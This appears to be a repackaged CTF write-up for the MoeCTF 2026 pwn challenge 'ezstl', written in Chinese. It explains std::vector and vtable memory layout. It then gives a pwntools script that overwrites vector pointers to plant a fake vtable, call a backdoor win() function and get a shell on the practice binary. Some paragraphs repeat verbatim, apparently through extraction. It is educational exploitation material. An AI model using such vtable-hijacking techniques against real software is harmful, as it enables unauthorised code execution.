# ezstl - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-24BE88C002ED0F78`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/jcshan709/writeup/ezstl.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/ezstl.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

打开你的 IDE（或者配置好插件的vscode），打开 pwn.cpp，Ctrl+左键 std::vector 跳转到 vector 的定义。 你会发现：std::vector中没有直接声明任何变量，只是一堆类型别名（typedef） 于是继续追踪父类 _Vector_base，发现内部声明了3个变量，部分代码如下： 经过一番研究，最终确定 std::vector 内部实际存着3个指针， 结合名称可知： _M_start: 指向缓冲区的起始位置（类似栈底） _M_finish: 指向存储的最后一个数据（最后push_back的）（类似栈顶） _M_end_of_storage: 指向缓冲区的末尾 在 x86_64 架构下，3个指针各占8字节， 即一个 std::vector 对象占据 0x18 个字节。

## Concept

打开你的 IDE（或者配置好插件的vscode），打开 pwn.cpp，Ctrl+左键 std::vector 跳转到 vector 的定义。 你会发现：std::vector中没有直接声明任何变量，只是一堆类型别名（typedef） 于是继续追踪父类 _Vector_base，发现内部声明了3个变量，部分代码如下： 经过一番研究，最终确定 std::vector 内部实际存着3个指针， 结合名称可知： _M_start: 指向缓冲区的起始位置（类似栈底） _M_finish: 指向存储的最后一个数据（最后push_back的）（类似栈顶） _M_end_of_storage: 指向缓冲区的末尾 在 x86_64 架构下，3个指针各占8字节， 即一个 std::vector 对象占据 0x18 个字节。

## Objective

Reproduce the documented solution for ezstl - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- std::vector` 容器的内部结构
- 一个简单的例子
- 分析源码
- 继续追踪`Profile

## Tools

python, pwntools, checksec, file

## Phases

### analysis: `std::vector` 容器的内部结构

打开你的 IDE（或者配置好插件的vscode），打开 pwn.cpp，Ctrl+左键 std::vector 跳转到 vector 的定义。 你会发现：std::vector中没有直接声明任何变量，只是一堆类型别名（typedef） 于是继续追踪父类 _Vector_base，发现内部声明了3个变量，部分代码如下： 经过一番研究，最终确定 std::vector 内部实际存着3个指针， 结合名称可知： _M_start: 指向缓冲区的起始位置（类似栈底） _M_finish: 指向存储的最后一个数据（最后push_back的）（类似栈顶） _M_end_of_storage: 指向缓冲区的末尾 在 x86_64 架构下，3个指针各占8字节， 即一个 std::vector 对象占据 0x18 个字节。

```cpp
pointer _M_start;
pointer _M_finish;
pointer _M_end_of_storage;
```

### analysis: 一个简单的例子

A类中声明了2个虚函数，定义相关对象后在内存中的结构如下图所示： vptr的位置因编译器而异，大多数情况位于对象的首部，在所有成员之前。 以上示例来自于：https://zhuanlan.zhihu.com/p/75172640

```cpp
class A {
public:
    virtual void vfunc1();
    virtual void vfunc2();
    void func1();
    void func2();
private:
    int m_data1, m_data2;
};
```

### analysis: 分析源码

先看main函数， 程序先在堆上分配了一块内存，用以存储一个HeapData对象

```cpp
HeapData *data = new HeapData;
Profile *profile = &data->profile;
StyleData *custom_style = &data->custom_style;
```

### analysis: 继续追踪`Profile`

可以看到，Profile中存了3个成员： name占了0x30个字节 styles是std::vector类型，占0x18字节 badge没有成员，但是有虚函数，所以存在一个0x8字节的虚表指针。 因此，我们可以梳理出Profile的内存结构：

```cpp
struct Profile {
    char name[0x30];
    std::vector styles;
    Badge badge;
};

class Badge {
public:
    virtual void show()
    {
        puts("guest badge");
    }
};
```

### analysis: 追踪`StyleData`

结构很简单，只存了一个单元素的指针数组。

```cpp
struct StyleData {
    void *slot[1];
};
```

### analysis: 分析二进制文件

拿到 pwn 题后的经典流程 checksec发现关键保护几乎全开，使得ROP这条路被封死了。 同时也没有保留调试信息，动态分析也不可行，只能从源码和反编译去静态分析。

```bash
checksec --file=pwn
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Full RELRO      Canary found      NX enabled    PIE enabled     No RPATH   No RUNPATH   No Symbols        No    0               3               pwn
```

### analysis: 深入分析

可以看到，程序内向外暴露了一个后门函数 win 。 那么我们的目标就非常明确了：想办法调用这个函数。 结合前面的分析，我们已经拥有了任意写入的能力，程序也只泄露了profile的地址，那我们能做的就是去控制profile中的成员。 在这之后，程序通过了check_badge间接调用了badge的虚函数，而这便是我们的突破点。 通过进一步分析，我们发现custom_style的内容是可控的，我们就可以将badge的虚表指针指向custom_style，再通过custom_style写入一个假虚表，指向win。

```cpp
extern "C" void win()
{
    puts("admin badge");
    system("/bin/sh");
}
```

### exploitation: Exploit！

接下来，便只需要按照流程来一步步编写 exploit 脚本即可。 最终 Exploit 脚本： 拿到flag： 恭喜拿下 300pts！

```python
from pwn import *
context(os='linux', arch='amd64')

port = 0 # 映射端口，开环境后自行修改
r = remote('localhost', port) if port != 0 else process('./pwn')

r.recvuntil(b'profile: ')
profile_addr = int(r.recvline().strip(), base=16)
r.recvuntil(b'name: ')

# 覆盖 styles（badge偏移量为+0x48）
payload = b'A' * 0x30               # 填充垃圾数据
payload += p64(profile_addr + 0x48) # 覆盖 start
payload += p64(profile_addr + 0x48) # 覆盖 end
payload += p64(profile_addr + 0x50) # 覆盖 end_of_storage
r.send(payload)

# 拿到 win 的地址
r.recvuntil(b'win: ')
win_addr = int(r.recvline().strip(), base=16)

# 将 win 的地址写入 custom_style
r.recvuntil(b'style data: ')
r.sendline(f'{win_addr}'.encode())

# 拿到 shell
r.interactive()
```

### exploitation: Exploit！ (command 2)

接下来，便只需要按照流程来一步步编写 exploit 脚本即可。 最终 Exploit 脚本： 拿到flag： 恭喜拿下 300pts！

```bash
cat /flag
<REDACTED_FLAG>
```

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/jcshan709/writeup/ezstl.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/ezstl.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
